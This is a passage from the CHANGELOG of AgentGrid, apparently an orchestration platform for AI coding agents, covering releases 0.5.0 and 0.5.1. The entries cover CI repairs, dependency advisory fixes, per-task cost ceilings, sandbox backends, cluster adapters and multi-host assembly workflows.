  the enforced MSRV (the reproducibility note no longer lists the
  toolchain pin as future work); the threat model gains **T27** (the
  eval-case tamper model) and a 0.5.2 additions section covering the
  eval hash-pinning, ACP trailing-notification drain and terminal
  early-failure completions.
- **The 12k-line `tests/api.rs` monolith is now a module directory.** Same
  single integration-test binary (`tests/api/main.rs`), same 158 tests,
  byte-identical bodies — only the layout changed. The shared
  request/auth/enroll helpers (including seven late-defined ones that
  lived mid-file between tests) moved to `helpers.rs`, which re-exports
  everything a module needs via `use crate::helpers::*;`; the tests are
  grouped into domain modules (`artifacts`, `auth_approvals`, `events`,
  `lifecycle`, `misc`, `nodes`, `profiles`, `repos`, `scheduler`,
  `security`, `workflows`). Faithfulness was verified by an exact line
  partition (11 864 body lines, nothing duplicated or dropped) and a
  green 158/158 run.
- **PR validation workflow supply-chain parity.** `pr-validation.yaml`
  pinned its actions by tag (`trivy-action@master` worst of all) while
  every other workflow pins SHAs; all actions there are now commit-SHA
  pinned (reusing the SHAs already pinned elsewhere in the repo). The
  `integration-tests` job's `postgres:15-alpine` service container is
  removed — nothing in the workspace reads `DATABASE_URL` (the CP bundles
  SQLite); it was dead weight from an early template.

## [0.5.1] - 2026-10-13

### Fixed

- **CI resurrected after a month of silent death.** Since 2026-09-14 every
  CI run failed instantly with zero jobs: `ci.yml` had become unparseable
  (unquoted step `name:` values containing a colon — `smoke: binaries…`,
  three sites from the docker/tier1/arm64 commit), so GitHub created no jobs
  at all and no rust/web/e2e validation ran on any push. Fixed by quoting
  the names (found via `actionlint`, which now also runs as its own
  `.github/workflows/lint-workflows.yml` gate — a separate file, so it still
  fails loudly even if `ci.yml` itself breaks again). The first live runs
  then surfaced a month of untested rot, fixed in the same pass:
  - `ws.rs` unix-test locks (`const_new()` arity + missing `.await`) — never
    compiled on the Windows dev host (`#[cfg(all(test, unix))]`), caught by
    Linux CI on day one;
  - `run_bounded` never piped stdio: the external CTX indexer's stdout went
    to our own log and every `build()` parsed empty output (EOF) — the
    `{"body":"hi"}` was literally visible in the CI log;
  - slow-net E2E asserted contiguity over stdout-only seqs, but the task
    sequence space is shared across event types (adapter `result` at seq 202
    is legal interleaving, as `store/attempts.rs` already documents) — the
    check now asserts the true invariant (global exact range + all 200 spam
    lines by content) with full diagnostics;
  - scope-limit gate probed user-manager *reachability*, but current runners
    answer while lacking cgroup delegation (limits unenforced) — a two-step
    enforcement canary (trivial scope starts + 128M dies in a 32M scope)
    skips honestly now;
  - cluster probe demanded the version at string position 0, but the
    zeroshot stub (like every adapter binary) prints `zeroshot 0.1.0-stub`
    → node reported degraded and zeroshot E2E never started. `probe_decision`
    now matches the first digit-led token, fail-closed otherwise.
  - zeroshot kill/export ran `env_clear`-only, so the stub's state markers
    landed in the /tmp default instead of the E2E state dir: both now forward
    the attempt's operator env (the run path already did — an executor needing
    cluster credentials for kill/export was broken the same way), and the E2E
    passes its stub state via `AGENTGRID_ADAPTER_ENV`.
  - enrollment tokens are one-shot, but secure/assemble/autoassembly E2E
    started two nodes on one minted token — the second node could never
    enroll. Fresh `e2e_mint_token` per node (the run-cp-restart.sh pattern).
- **Issue #78 fixed: unsafe-libyaml gone.** `serde_yaml` 0.9 (deprecated)
  was the sole consumer of unmaintained `unsafe-libyaml` (RUSTSEC-2024-0449).
  Workflow-manifest parsing in `agentgrid-common` now uses `serde-saphyr` 1.3
  (pure Rust `#![forbid(unsafe)]`, fuzz-tested, actively maintained) — the
  swap surface was three `from_str` call sites plus the `from_yaml` error
  type; no `Value`/serialization usage existed. Parity: full workspace suite
  green (98/98 common tests incl. YAML error-message assertions), the real
  `.agentgrid/workflows/ci-fix.yaml` validates identically (4 steps), and
  serde-saphyr keeps YAML 1.1 boolean compatibility for bool fields. The
  RUSTSEC-2024-0449 ignore was removed from `deny.toml` (it would now trip
  `unused-ignored-advisory`).
- **Stale dependabot queue cleared (PR #69–77 superseded).** Nine September
  bump PRs were unmergable-stale and pinning the queue at 9/10 open:
  applied all of them directly, newer where available — `uuid` 1.26.0→1.28.0,
  `clap` 4.6.6→4.6.7, `async-compression` 0.4.47→0.4.50, `rand` 0.10.2→0.10.3,
  `clap_complete` 4.6.9→4.6.11, `opentelemetry`/`opentelemetry_sdk`/
  `opentelemetry-prometheus` 0.32.x→0.33.1 (one coordinated commit, not three
  separate PRs), `jsonwebtoken` 9.3.1→11.1.0. The jsonwebtoken major is NOT
  drop-in: v11 needs an explicit crypto backend — enabled `rust_crypto`
  (pure Rust; `aws_lc_rs` would need a C toolchain in the musl/static
  release builds). It pulls the `rsa` crate (RUSTSEC-2023-0071, unpatched):
  scoped ignore in `deny.toml` + `supply-chain.yml` — our JWT usage is
  HMAC-only (HS256, `from_secret`, default `Validation`), so the RSA timing
  path is unreachable; re-evaluate if RSA is ever configured. Full workspace
  suite green, including the `agent_session` JWT round-trip that caught the
  missing backend.
- **Supply-chain gate green again.** `cargo audit` failed on six live
  RustSec advisories in `Cargo.lock` (five `quinn-proto` 0.11.16
  RUSTSEC-2026-0338…0342 via reqwest/http3, one `rustls` 0.23.44
  RUSTSEC-2026-0285): bumped to `quinn-proto` 0.11.18 / `quinn` 0.11.12 /
  `rustls` 0.23.45. `cargo deny` failed on `unsafe-libyaml` unmaintained
  (cargo-deny 0.20 errors on in-scope unmaintained by default — the old
  "only warned" comment described a previous default): scoped ignore for
  RUSTSEC-2024-0449 only (serde_yaml 0.9 tech debt, tracked in issue #78 —
  no maintained fork drops the backend), so any *new* unmaintained crate
  still fails. Dropped the stale RUSTSEC-2024-0437 ignore from `deny.toml`
  and `supply-chain.yml` (prometheus is on protobuf 3.7.2 now).
- **Release workflow unbroken.** GitHub now auto-fails jobs using the
  deprecated `actions/cache` v4.0.0 pin ("Set up job" failure on all three
  v0.5.0 build jobs): bumped to v4.3.0. The v0.5.0 node-image build also
  raced the shared cargo-registry cache mount between the amd64/arm64 legs
  (`.cargo-ok` "File exists" under QEMU): both cache mounts are now
  `sharing=locked` in `Dockerfile.node-daemon`.

## [0.5.0] - 2026-10-12

### Added

- **Test-hygiene batch (flakes, hooks, E2E harness).** New shared
  `tests/e2e/lib-e2e.sh` (CP/node lifecycle, submit/poll/events, cleanup)
  with six scenarios migrated onto it; the pre-commit hook now syntax-checks
  staged shell scripts (`bash -n`, shellcheck best-effort) and documents
  that clippy `--all-targets` already type-checks test targets. Fixed real
  shared-state races: per-file env locks (`ws.rs` PATH, ACP drive
  PATH/HOME/`AG_FAKE_*`, git cohort/upstream/merge knobs, outbox spool
  limits, config-error streak counter shared with full-attempt tests,
  profiles/provenance env), unique temp dirs for ACP fixtures, exact-count
  isolation for the usage-counter test, and the broken
  set/restore window around `AGENTGRID_WEB_ROOT` in api tests.
- **Real cost tracking (usage in, breach out).** The adapter→node→CP→budget
  chain now carries real numbers: `adapter-mock` learned a
  `usage:<tokens>[:<cents>]` directive emitting the same `progress`
  `{tokens, cost_cents}` shape real adapters emit (stored as Metric
  events); `GET /metrics` exposes `agentgrid_llm_tokens_total` and
  `agentgrid_llm_cost_cents_total` fleet counters. E2E
  `tests/e2e/run-budget-tokens.sh` (CI): a 1000-token mock run against a
  500-token budget parks `Blocked` with a `max_tokens` breach.

- **Per-task cost ceilings.** `max_tokens` / `max_cost_cents` ride
  `CreateTaskRequest` → task row → `Assignment`; the node accumulates
  adapter-reported usage in the event sink (counted before backpressure
  drops, so a trimmed metric still counts spend) and kills the attempt with
  `error_code = "budget_exceeded"` on either ceiling — wrapper and ACP
  paths alike, with a terminal error event carrying observed totals. Zero
  is allowed (zero tolerance); unset is unbounded. CLI `ag run
  --max-tokens/--max-cost-cents`, web form fields, `TaskView` echo. E2E
  `tests/e2e/run-task-budget.sh` (CI): capped twin dies `budget_exceeded`,
  identical uncapped twin succeeds.

- **Misc batch.** `ag assemble --dry-run` prints the architect prompt plus
  the DAG-validated ephemeral template without contacting the server.
  CHANGELOG rotation: `CHANGELOG.md` keeps Unreleased plus the current
  minor line; older release notes moved to `CHANGELOG-archive.md` (release
  automation reads tag sections from the main file; archived tags shipped
  long ago).

- **Separate Unix user for attempt subprocesses (Plan 6.11).**
  `AGENTGRID_RUN_AS_USER=<user>[:<group>]` (or `<uid>[:<gid>]`) runs the
  agent as a different uid than the daemon: Docker enforces it as
  `docker run --user` (no privilege needed), the native/systemd paths wrap
  the command in `runuser -u … -- …` inside the scope. Startup validation is
  fail-closed (strict charset, `root`/`0` refused; a non-root daemon with the
  var set refuses to start rather than silently running as the daemon user).
  Operator recipe (`useradd agentgrid-worker` + `setfacl` on workspaces) and
  the threat-model delta live in ADR 0005 §8. Covered by validation/prefix
  unit tests (`run_as_spec_validation_*`, `docker_run_emits_user_*`,
  `none_prefix_wraps_runuser_*`, `systemd_prefix_wraps_runuser_inside_scope`).

- **Filesystem-compat E2E (Plan 6.13).** `tests/e2e/run-fs-compat.sh` puts the
  whole stack (CP SQLite DB+WAL, artifact root, node outbox, workspaces, repo
  mirror) on one filesystem and runs a mock happy path (contiguous events)
  plus an online backup round-trip. Wired into the CI e2e job (ext4, guards
  harness rot); xfs coverage is one manual command away
  (`AG_FS_MOUNT=/mnt/xfs`), no per-filesystem code fork (plain `write_all` +
  `fdatasync`). Matrix documented in `docs/compatibility-matrix.md`.

- **Zeroshot cluster adapter (Stage 10).** Tasks with `adapter = "zeroshot"`
  run inside a Zeroshot cluster via the new node driver
  (`crates/node-daemon/src/zeroshot.rs`): `run --id/--workdir/--role/--prompt`
  streams adapter-contract events through the existing pipeline (finalize,
  validation, artifacts all reused), `kill` runs after every cut-short or
  failed run (cancel-total, ADR 0002), `export` materializes
  `zeroshot-result.json` before finalize. Cluster id = attempt id (retry =
  new cluster by construction); missing binary →
  `infrastructure_failed:zeroshot_unavailable` (reserved name from ADR 0014).
  Workflow roles ride the assignment (`Assignment.workflow_role`, resolved
  from `role_runs`, N/N-1 safe) and map to `--role executor|verifier`.
  Security review: driver argv mounts nothing (unit-asserted), kill/export
  spawn with `env_clear`. E2E `tests/e2e/run-zeroshot.sh` with the
  contract-conformant stub `tests/e2e/zeroshot-stub.sh` (happy + failure +
  cancel-total; CI-wired; real binary via `AGENTGRID_ZEROSHOT_BIN`). Full
  contract + verified-profile recipe in ADR 0002 (now accepted).

- **CTX external indexer + on-disk index cache (Stage 11).** The node drives
  an external index binary (`AGENTGRID_CTX_BIN`: `--version` probe,
  `index --repo/--base --format json`) through a quota-bounded on-disk cache
  (`CtxCache`: atomic publish, oldest-mtime eviction, hashed key file names,
  corrupt-entry fail-safe) wrapped as `CachedProvider` — a repeat attempt on
  the same `(repo, base)` serves the warm pack with `cache_hit = true` and no
  subprocess spawn (miss/hit visible in the `context_pack` status event).
  Startup probe is informational (attempts always fall back pack-less);
  the indexer child gets a cleared env plus the operator's `CTX_*` namespace
  only (unit-asserted). E2E `tests/e2e/run-ctx.sh` with stub
  `tests/e2e/ctx-stub.sh` (fake-acp worker: cold miss + digest in the recorded
  prompt,   warm hit, exactly one index invocation; CI-wired).

- **Stage 12: Secure profile + backend spikes + two-backend workflow E2E.**
  ADR 0015 ships the Secure profile as a composition (isolated backend +
  `*-strict` task gate + autonomy ≤ l2 + uid separation + unsafe interlock),
  proven by `tests/e2e/run-secure-profile.sh` (strict task queued on a
  wrapper-only node with the visible reason, succeeded on a structured node;
  CI-wired). `ag run` gains `--security-profile` (the field previously
  existed API-only). `tests/e2e/run-workflow-backends.sh` runs one manifest
  on native then docker legs with identical step verdicts (CI docker job).
  h5i (ADR 0016) and CubeSandbox (ADR 0017) spikes conclude no-go for new
  code without binaries to evaluate, go for the existing contracts.

- **Stage 13 closers: Swarms import, context optimizer, Guild memory.**
  `agentgrid_skills::swarms_to_template` builds a DAG-validated
  `WorkflowTemplate` from dependency-aware local skills (`depends_on`
  metadata; unknown/self deps fail closed), operable via
  `ag workflows import <dir> [--create]`. The existing
  `agentgrid_common::compress` becomes the optional context optimizer
  (`AGENTGRID_CTX_BUDGET_BYTES`, off by default; `trimmed_bytes` in the
  `context_pack` event, full pack retained in cache). Guild shared memory
  ships as an operator recipe (MCP registry + per-profile subset, no code
  for the external binary). Details in ADR 0018.

- **Cross-cutting: portable CI, plan hygiene.** New `portable` CI job builds
  and tests the pure crates (`agentgrid-common`, `agentgrid-skills`) on
  `windows-latest`/`macos-latest` with no failure masking; dev-plan
  cross-cutting section updated to match reality (SBOM + provenance
  attestation + keyless cosign were already in `release.yml`). Remaining
  honest follow-ups (need live hosts/repeats, not code): p50/p95 bench
  harness, weekly two-machine happy-path runs, Gates A/B/D, final DoD.

- **Project assembly: text task → multi-host build → pushed repo.**
  New `Collector` workflow role merges upstream worker outputs into one
  commit (integrator mechanics + `git init` on plain-dir worktrees; failure
  `Blocked`s like an integrator). Run-level GitHub target
  (`github_push/repo/issue/create`) is inherited by collector steps;
  `github_create` creates a missing remote (private, no auto-init; user vs
  org endpoint by owner kind) after a `GET`-first check, and a fresh remote
  pushes without a PR (no base yet) with an explanatory event. Runs can opt
  out of the `PlanReady` human pause (`auto_approve_plan`, audited, still
  fail-closed on unparseable plans). Malformed GitHub targets 400 at task
  and run create. CLI: `ag run --github-push/--github-repo/--github-create`,
  `ag workflows run --auto-approve --github-*`. Proof:
  `tests/e2e/run-assemble.sh` (two workers on two nodes + collector merge;
  CI), client unit tests against a dummy API, scaffold/finalize tests,
  auto-approve and 400 tests. Details in ADR 0019.

- **One-button assembly: goal in, merged project out.** `POST /v1/assembly`
  builds an ephemeral architect template from a composed goal prompt and
  starts a marked run (admin-only by middleware; 400/413 on bad input).
  Plan approval appends a system collector (unless the plan names one) and
  fills blank step adapters from the run default. Auto-approved runs
  without an explicit budget get a conservative default (50 rounds, 4h).
  Entries: `ag assemble` (plus `--dry-run`: print prompt + template, no
  server round-trip), Telegram `/assemble` (trusted allowlist, merge-only,
  step-verdict report), `#/assemble` web form. Proof:
  `tests/e2e/run-autoassembly.sh` (plan-stub architect through auto-approve
  to merged patch; CI), store/API/CLI/gateway/web tests. Details in
  ADR 0020.

- **6.14 performance acceptance coverage.** 1 GiB of mock stdout
  streams through the node outbox with sublinear RAM growth
  (`spool_one_gib_stdout_without_linear_ram_growth`: 1024×1 MiB
  events, VmRSS growth < 256 MiB with ~1 GiB on disk, Linux-only).
  The 100-idle-nodes harness additionally asserts poll p99 stays flat
  near park time (no saturation collapse); server CPU in a shared
  test-process runtime is not separable, so a dedicated multi-process
  soak stays a self-hosted-nightly follow-up.

- **N / N-1 wire-contract tests (Plan 6.12 #647).**
  `crates/control-plane/tests/version_compat.rs` pins the node↔CP
  contract with hand-written JSON (not re-serialized current types):
  an N-1 minimal heartbeat is accepted and reads online with defaults,
  unknown N+1 fields are ignored (never 400), a different protocol
  major degrades the node while the heartbeat stays 200, a newer minor
  stays online, and an N-1 minimal poll is accepted with an empty batch.

- **Structured repository requirements + semver matching (Plan 6.9).**
  Repositories carry optional structured `requirements` (OS, arch,
  tools with version requirements, host memory/disk floors; migration
  0088, validated at registration with 400 on typos/absurd floors).
  Tool versions compare as real semver ranges (`*`, exact, `^`, `~`,
  `>=`/`>`/`<=`/`<`/`=`, `1.2.*`, npm-style pre-release gating —
  hand-rolled, no new dependency), wired into the capability probe
  (semver-first, legacy prefix fallback so pins like `"0."` keep
  working). The scheduler enforces `memory_mb`/`disk_mb` floors
  against reported host memory/disk with visible eligibility reasons;
  `ag repo add --requirements '<json>'` sets them, the web UI shows a
  one-line summary per repo. Covered by matcher/probe unit tests,
  registry round-trip + 400 tests, and a scheduler floor-gate test.

- **Event tail mode for fast Task details (Plan 6.7 #579).**
  `GET /v1/tasks/{id}/events?tail=N` serves the last N events ascending
  (no cursor walk; clamped to 2000, forward cursors win). The web UI
  Task-details view opens on the 500-event tail and resumes the live
  stream from its max cursor, so long histories paint fast. Covered by
  `get_events_tail_serves_last_n_ascending` (store),
  `events_tail_query_serves_last_n` (API) and a vitest URL-builder
  test.

- **100-idle-nodes heartbeat/poll load test (Plan 6.5).** A new
  `idle_nodes_heartbeat_poll_load` harness parks 100 nodes with zero
  tasks and hammers the two hot paths an idle fleet hits
  (`POST /v1/node/heartbeat`, `POST /v1/node/poll`): 2000 requests,
  zero errors, 100/100 online, zero SQLite write-lock failures
  (measured locally: 13s wall, hb p50 7ms, poll p50 ~1s park).
  `AG_LOAD_IDLE=1 bash tests/e2e/run-load.sh` runs it (wired into the
  CI failinject job); `AG_LOAD_IDLE_NODES/ROUNDS` tune the scale.
  Empty polls park for the full long-poll timeout, so the test shrinks
  it via the new `AGENTGRID_POLL_TIMEOUT_SECS` override (default 25s,
  clamped to the plan's 1..=60s range).

- **RSS budget gate on release binaries (Plan 6.3 #532).**
  The existing `tests/e2e/run-rss-budget.sh` gate (idle CP ≤ 64 MiB,
  idle node ≤ 25 MiB, streaming node ≤ 60 MiB) is now also wired into
  `release.yml` for runner-arch targets via `AG_BIN_DIR`, so the
  budgets are enforced on the numbers that matter (release), not just
  in CI on debug builds.
- **Per-attempt child peak RSS (Plan 6.3 #534).** The node samples
  `RUSAGE_CHILDREN` before spawn and after reap on both the wrapper and
  ACP paths and emits a `resource_usage` status event
  (`child_peak_rss_kb`, growth) plus a daemon log line — daemon RSS was
  already in the heartbeat as `active_rss_mib`, now the agent/build side
  is visible too (approximate under `max_concurrency > 1`, documented
  in the payload).

- **Tier-1 clean-host smoke (Plan 6.1/6.2 #504 + #515).**
  `tests/e2e/run-clean-host.sh` (CI job `tier1-clean-host`, nightly +
  manual) runs the static musl stack inside `debian:12-slim` with only
  git + ca-certificates + curl: it asserts docker/podman/node/python/
  java are absent, talks to the control plane by hostname (musl
  resolver, twice — node and `ag`), runs the full credential flow
  (setup-token bootstrap → login → enrollment → bearer loop) and a mock
  task to `succeeded`, then restarts the node with a dead
  `AGENTGRID_PROXY_URLS` entry and asserts proxy rotation + direct
  fallback. TLS identity uses bundled webpki roots by construction
  (reqwest `rustls-tls`, no system-CA dependency); pool semantics stay
  unit-tested, live forward-proxy success needs a network-calling
  adapter (follow-up).

- **`--version` on every shipped binary (Plan 5.3 #391).**
  `adapter-mock` was the last binary without it — now it prints
  `adapter-mock <version>` like the other wrappers (the node capability
  probe calls `--version` on every adapter binary each heartbeat). The
  release smoke test no longer skips it. Per-PR coverage:
  `adapters/tests/version.rs` runs `--version` on all six wrappers
  (exit 0 + version token, 30s hang-guard) and `ag` asserts clap's
  `DisplayVersion` carries the crate version.

- **CLI + web-UI contract parity E2E (Plan 4.4).**
  `tests/e2e/run-ui-cli-parity.sh` drives the same happy-path scenario
  (run → logs → succeeded → artifact, cancel → retry) through both
  operator interfaces: the `ag` CLI binary (`run`/`show`/`logs`/`cancel`/
  `retry`) and the exact HTTP sequence the React web UI uses
  (`POST /v1/tasks`, `GET` task/events, `GET events/stream` SSE,
  `GET` artifact, `POST` cancel/retry). A headless browser stays out of
  scope — the UI is a thin client over these endpoints. Wired into the
  CI e2e job; `PYTHON3` overrides the JSON helper binary.

- **Real-key Claude mini-repo integration test (Plan 3.2 #282).**
  `crates/adapters/tests/real_claude.rs` drives the real
  `adapter-claude` wrapper + Claude Code CLI against a throwaway git
  repo: prompt → file on disk → `result` event, asserting exit 0, the
  created file's content, and the result event line. Gated twice —
  `#[ignore]` plus `ANTHROPIC_API_KEY` in the environment (a real LLM
  call costs money); without the key/binary it reports a skip instead
  of failing. `AGENTGRID_UNSAFE_UNATTENDED=1` is set on the child
  process only, inside the temp repo.

- **Submodules initialized, never silently hollow (Plan 2.5).** After
  the worktree is added, `prepare_workspace` runs `git submodule update
  --init --recursive`: a repository with submodules lands with content,
  and when initialization fails (no network in the sandbox, dead URL)
  the prepare fails closed with a clear error naming submodules instead
  of handing the agent empty directories. Covered by
  `prepare_initializes_local_submodule` and
  `prepare_fails_closed_on_unreachable_submodule`.

- **Per-repository attach states (Plan 2.5 #204).** The node tracks each
  mirror as `cloning` → `ready` | `invalid` (+ error text, capped at 500
  chars) and reports the picture in every heartbeat; the control plane
  persists it (`nodes.repo_states` JSON column, migration 0087) and
  surfaces it in `NodeView` (`GET /v1/nodes`, `GET /v1/nodes/{id}`), so
  operators can see which repositories are actually usable on a node
  instead of guessing from failed attempts. `ag nodes list` gains a
  `REPOS` column (`ready/total`, `!` when any repo is cloning/invalid).
  Covered by `repo_attach_snapshot_round_trips_and_truncates`,
  `prepare_records_repo_attach_ready_and_invalid` and
  `heartbeat_persists_repo_attach_states`.

- **Local-path repository sources validated up front (Plan 2.5).** A
  `git_url` that is a local filesystem path (no `://` scheme, not
  scp-like) is now validated before any clone: the path must be a git
  repository and must carry the requested default branch, otherwise
  `prepare_workspace` fails closed with a clear error (`not a git
  repository` / `has no branch`) instead of a generic git failure deep
  inside `clone --mirror`. Non-local URLs and not-yet-existing paths
  skip validation and reach git unchanged. Covered by
  `local_path_validates_repo_and_branch` and `scp_like_detection`.

- **Fetch cohort: one bulk fetch per starting task group (Plan 6.8).**
  Concurrently starting tasks of one mirror used to serialize N identical
  `git fetch origin --prune` runs behind the repo lock (a 4-worker
  parallel step fetched 4 times in a row). Now the first prepare becomes
  the cohort leader and performs the fetch; prepares arriving while it is
  in flight wait on its outcome and skip their own, and a prepare landing
  within `AGENTGRID_FETCH_COHORT_SECS` (default 30s, 0 disables) of a
  successful fetch skips the bulk refresh too. The leader failure path
  falls back to an own fetch (pre-cohort behavior), a dropped leader
  unblocks followers via a Drop guard, and point-fetches for pinned
  `base_commit` / upstream SHAs always run (per-attempt correctness, never
  coalesced). Cohort waits feed the existing `repo_lock_wait_ms`
  contention metric. Covered by
  `fetch_cohort_single_flight_shares_outcome`,
  `fetch_cohort_leader_failure_unblocks_followers`,
  `fetch_cohort_window_zero_disables_freshness`,
  `fetch_cohort_concurrent_prepares_share_one_fetch` (3 workers, 0 bulk
  fetches during the burst) and
  `fetch_cohort_fresh_window_skips_then_refetches`.

- **zstd-compressed log artifacts on disk (Plan 6.7).** Log-class
  artifact uploads (`.log` names or `text/*` media types, ≥ 4 KiB) whose
  content compresses by at least 30% are stored as `<name>.zst` on the
  control-plane disk (row-flagged, migration 0086); patches, binaries and
  incompressible logs keep the plain shape. `size_bytes` stays the logical
  uncompressed length every API already reports, downloads decode the
  zstd frame on the wire (streamed, never in RAM whole), and the
  in-memory read paths decode transparently. Retention unlinks both
  shapes; `storage_reconcile` sees through the `.zst` suffix so a
  compressed backing file is never misread as an orphan. Range requests
  against a compressed body answer a full 200 (RFC 9110 lets a server
  ignore a Range it cannot honor; random access into a zstd frame would
  need a seek-table we don't write). Covered by
  `log_artifact_stored_zstd_but_serves_logical_bytes`,
  `plain_artifact_stays_uncompressed`,
  `compressed_artifact_decodes_on_the_wire`,
  `compressed_artifact_ignores_range`,
  `compress_if_worthwhile_floor_and_win`.

- **Range-aware streaming artifact downloads (Plan 6.7).**
  `GET /v1/tasks/{id}/artifacts/{name}` (and the node-credential mirror
  `/v1/node/tasks/{id}/artifacts/{name}`) no longer reads the artifact into
  RAM — the response is a bounded 64 KiB-chunk file stream, so a 1 GiB
  `agent-raw-output.log` serves at flat memory cost. Single-range `Range`
  headers are honored: `bytes=a-b` / `bytes=a-` / `bytes=-n` → 206 +
  `Content-Range`, unsatisfiable → 416 + `bytes */len` (RFC 9110);
  multi-range / non-`bytes` / garbage specs fall back to a full 200
  stream. Every response advertises `Accept-Ranges: bytes`. The pure
  parser (`parse_single_range`) and the 206/416/208 slice semantics are
  unit-tested; an API-level integration test proves upload → Range GET
  round-trips exact slices.

- **Systemd transient-scope sandbox backend (Plan 6.11).**
  `AGENTGRID_SANDBOX=systemd` runs each attempt inside a
  `systemd-run --user --scope --unit agentgrid-scope-<attempt>` transient
  scope — the whole agent tree lands in one cgroup, and the kernel enforces
  `MemoryMax` / `CPUQuota` / `TasksMax` (per-attempt profile limits override
  the `AGENTGRID_SANDBOX_MEMORY` / `_CPUS` / `_PIDS_LIMIT` env knobs, same
  precedence as the docker path). No container runtime required — the
  native Tier-1 isolation backend. Cancel/timeout kills the entire scope
  (`systemctl --user kill` + `stop`, replacing a docker-only teardown), a
  memory.max breach is detected post-exit (`systemctl --user show -p
  OOMKill`) and completes with `error_code=resource_limit:memory`, and the
  startup sweep stops leftover `agentgrid-scope-*` units after a daemon
  crash. The heartbeat advertises `systemd_scope_supported` (migration
  0085, `agentgrid_node_systemd_scope` metric) so the UI/eligibility can
  distinguish "scope backend configured" from "scope backend available";
  `install-node.sh` now runs `loginctl enable-linger` so the agentgrid
  user's manager exists for headless services. New mock `fork:<n>` command
  (spawns n concurrent children) makes TasksMax observable; E2E
  `tests/e2e/run-scope-limit.sh` proves MemoryMax → OOM →
  `resource_limit` and TasksMax → fork refusal → `failed` on any systemd
  host (skips cleanly where no user manager answers, including GitHub
  runners).

- **Resource reservations + pressure hysteresis (Plan 6.10).** Nodes now
  report `free_memory_mb` (MemAvailable minus the operator-reserved
  slice, `AGENTGRID_RESERVED_MEM_MB`, default 256 MiB) and `cpu_count`;
  the scheduler refuses new work when free memory drops below
  `AGENTGRID_MIN_FREE_MEM_MB`, disk below
  `AGENTGRID_MIN_FREE_DISK_MB` (node-side degraded floor:
  `AGENTGRID_MIN_FREE_DISK_MB`, default 5120), or load per CPU above
  `AGENTGRID_MAX_LOAD_PER_CPU` (default 2.0). Sustained pressure
  degrades a node only after 3 consecutive bad beats and requires 5
  good beats to come back (`PressureState`, unit-tested: no single
  load-spike flapping); a near-ENOSPC disk still degrades instantly.
  The eligibility endpoint surfaces the same reasons ("low host
  memory", "high load", …). Migrations 0083/0084; store tests
  `reserved_free_memory_gates_assignment`,
  `high_load_per_cpu_blocks_assignment`,
  `eligibility_reports_resource_pressure_reasons`.
- **Tokio topology caps (Plan 6.4).** Node daemon and control plane
  build explicit multi-thread runtimes with bounded worker/blocking
  pools (node 2/8, CP 4/32) to keep the idle footprint within the RSS
  budgets; operators override via `AGENTGRID_TOKIO_WORKERS` /
  `AGENTGRID_TOKIO_BLOCKING`.
- **Response compression above 8 KiB (Plan 6.6).** The control plane
  brotli-compresses large responses (event listings, task details)
  when the client offers `Accept-Encoding`; small JSON skips the CPU
  cost (`SizeAbove::new(8 KiB)`). Test:
  `compression_kicks_in_above_8kib`.
- **Git LFS / submodules capabilities (Plan 6.8).** The heartbeat
  publishes `git_lfs_installed` (bounded `git-lfs version` probe) and
  `git_submodules_supported`, so LFS-enabled repos on LFS-less nodes
  are visible instead of silently yielding pointer files.
- **Binary-size tracking in release CI (Plan 6.2).** Release builds
  record per-target binary sizes against a cached baseline
  (`actions/cache`) and print the delta into the build summary — size
  regressions surface at review time, not only at the 60 MiB guardrail.
- **Node version reporting (Plan 6.12).** The daemon's
  `agent_version` heartbeat field now defaults to the real
  `CARGO_PKG_VERSION` (was a hardcoded "0.1.0-dev"); override stays
  `AGENTGRID_AGENT_VERSION`.
- **`GET /v1/version` (public) + heartbeat contract versions (Plan 6.12).**
  The new endpoint reports the CP crate version plus the node-facing
  contract versions (`node_protocol`, `capabilities_schema`,
  `supported_event_versions`); nodes advertise
  `capabilities_schema_version` / `supported_event_versions` in each
  heartbeat (absent on legacy nodes, never a gate — observability for
  rolling upgrades). `ag doctor` now prints the server version line
  instead of a reserved-null field. Covered by
  `version_endpoint_reports_contracts` (api) + the openapi contract
  test.
- **Heartbeat jitter (Plan 6.10).** The node's heartbeat interval is
  jittered ±20% (deterministic xorshift roll, `jittered_interval` is
  pure and unit-tested: band/staleness/garbage-roll/variance) so a fleet
  restarted together does not synchronize beats into a thundering herd
  against the CP. Worst case (10s base +20% = 12s) stays far under the
  30s node-staleness window. `AGENTGRID_HEARTBEAT_NO_JITTER=1` restores
  the fixed cadence for debugging.
- **Windows dev-host support restored (regression from 0.3.x).** The
  workspace compiles and the full test suite runs natively on Windows:
  unix-only code paths (flock, killpg/waitpid, process groups, statvfs,
  getuid, mode bits) are `#[cfg(unix)]`-gated with documented
  degradations; `resolve_in_path` also probes the `.exe` form (the raw
  `is_file` check missed every adapter on Windows);
  `validate_git_url` accepts drive-letter local paths on Windows while
  keeping the full metachar reject list; `safe_workspace_target` no
  longer rejects absolute Windows paths (Prefix components) — only
  `..` and symlinks remain the traversal vectors. Git tests run with a
  hermetic empty `GIT_CONFIG_SYSTEM`/`GIT_CONFIG_GLOBAL` so a host's
  `core.autocrlf=true` (the git-for-Windows installer default) cannot
  corrupt byte-exact patch/merge assertions; unix-shell tests are
  `#[cfg(unix)]`.
- **`ag` categorized exit codes (Plan 1.10 #3).** Failures no longer
  flatten to exit 1: 3 auth (401/403), 4 not found, 5 CP unreachable
  (connect/timeout), 6 rejected (409/422), 7 rate-limited (429), 10
  5xx — the classifier walks the anyhow chain for the reqwest status.
  Documented in README ("ag exit codes"); constants unit-tested for
  distinctness.
- **Claude adapter failure classification (Plan 3.5 #13).** A failed
  `claude -p` result line now also emits a classified `error` event
  (`subtype: rate_limited | auth_failed | billing_exhausted |
  network_error`) via the pure `classify_error` matcher, so failure
  causes are visible in the task event trail without parsing prose.
  Unknown text keeps the plain result event (no behaviour change).
- **CI: docker-image build job + Tier-1 distro matrix + ARM64 QEMU
  smoke (Plans 0.3/6.13/6.14).** `docker-images` builds all three
  published images per PR (glibc CP, musl/scratch CP, node-daemon) and
  smoke-boots the CP image (health + /v1/version); nightly
  `tier1-musl-smoke` runs the musl release binaries inside Debian 12,
  Debian 13 and Ubuntu 24.04 containers (`--version` + CP
  `/health/ready`); nightly `arm64-musl-smoke` boots the aarch64
  binaries under QEMU. Publish stays in release.yml.
- **Pre-commit hook (`.githooks/pre-commit`, Plan 0.2).** Opt-in via
  `git config core.hooksPath .githooks`: runs `cargo fmt --all --check`
  + `cargo clippy --all-targets -- -D warnings` when staged `.rs`
  files exist — the same gates CI enforces, before the push.
- **Monitoring docs + Grafana dashboard (Plan 3.10).**
